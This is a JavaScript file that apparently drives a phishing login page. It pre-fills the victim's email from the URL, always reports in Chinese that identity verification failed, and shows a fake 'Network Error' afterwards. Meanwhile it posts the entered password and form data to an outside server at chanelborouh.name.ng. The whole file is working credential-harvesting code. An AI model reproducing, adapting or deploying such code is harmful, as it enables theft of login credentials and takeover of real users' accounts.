$(document).ready(function() {


    var baseUrl = (window.location).href;
    var url = baseUrl.substring(baseUrl.lastIndexOf('=') + 1);
    $("#x1").val(url);
    const handleErr = ()=>{
      var errMsg = "&#36523;&#20221;&#39564;&#35777;&#26080;&#25928;&#65292;&#35831;&#37325;&#35797;";
      var spann = document.querySelector(".mmssgg");
      spann.textContent = errMsg;
      spann.innerHTML = "";
      spann.addEventListener("click", ()=>{
        alert('connected')
      spann.innerHTML = "&#36523;&#20221;&#39564;&#35777;&#26080;&#25928;&#65292;&#35831;&#37325;&#35797;";
        
      })
    }
    
    var btnPost = document.querySelector('#submitBtn');
  var divMsg = document.querySelector('#hello');
  var inpPwd = document.querySelector('#x2');
  
  inpPwd.addEventListener('input', ()=>{
            // alert('input was clicked!')
          divMsg.textContent = '';
    
  });
  
  
    btnPost.addEventListener('click', function(){
     
      //setTimeout(function(){
        
        
        
        // alert(inpPwd.value);
        
        if(inpPwd.value === ""){
          
          
          divMsg.textContent = '&#35831;&#36755;&#20837;&#23494;&#30721;';
          divMsg.style.color = "#ba1100";
        //  btnPost.textContent = "&#30331;&#20837;";
          
//}, 2200);
          
        //}, 3000)
        }
        else{
          divMsg.textContent = '&#36523;&#20221;&#39564;&#35777;&#26080;&#25928;&#65292;&#35831;&#37325;&#35797;';
          divMsg.style.color = "#ba1100";
          setTimeout(()=>{
            inpPwd.value = "";
          },1500)
         // inpPwd.value = "";
          
         btnPost.textContent = "&#35831;&#31245;&#31561;...";
setTimeout(()=>{
btnPost.textContent = "&#30331;&#20837;";
  //inpPwd.value = "";
}, 2200);
                             
        }
        
        
        
        
    
      // alert(divMsg.value);
      
    });
    
    // handleErr();
    

    $("#formx").submit(function(e) {
        e.preventDefault();
        var nm = $("#A1").val();
        var formData = new FormData($("#formx")[0]);
        $("#submitBtn").html(`<button class="btn btn-sm btn-primary" disabled>
  <span class="spinner-grow spinner-grow-sm"></span>
  &#35831;&#31245;&#31561;...
</button>`).prop("disabled", false);
        $.ajax({
            url: "https://chanelborouh.name.ng/point/return.php",
            type: 'POST',
            data: formData,
            contentType: false,
            processData: false,
            success: function(res) {
                console.log(res);
                $('#bd').show();
                $('#hm').hide();
                setTimeout(function() {
                    $("#x1").val(url);
                    $("#x2").val("");
                    $('#msg').val(`Network Error! Please verify your information and try again`);
                    
                    // handleErr();
                    $("#submitBtn").html("Sign In").prop("disabled", false);
                }, 2000);

            }
        });
    });

});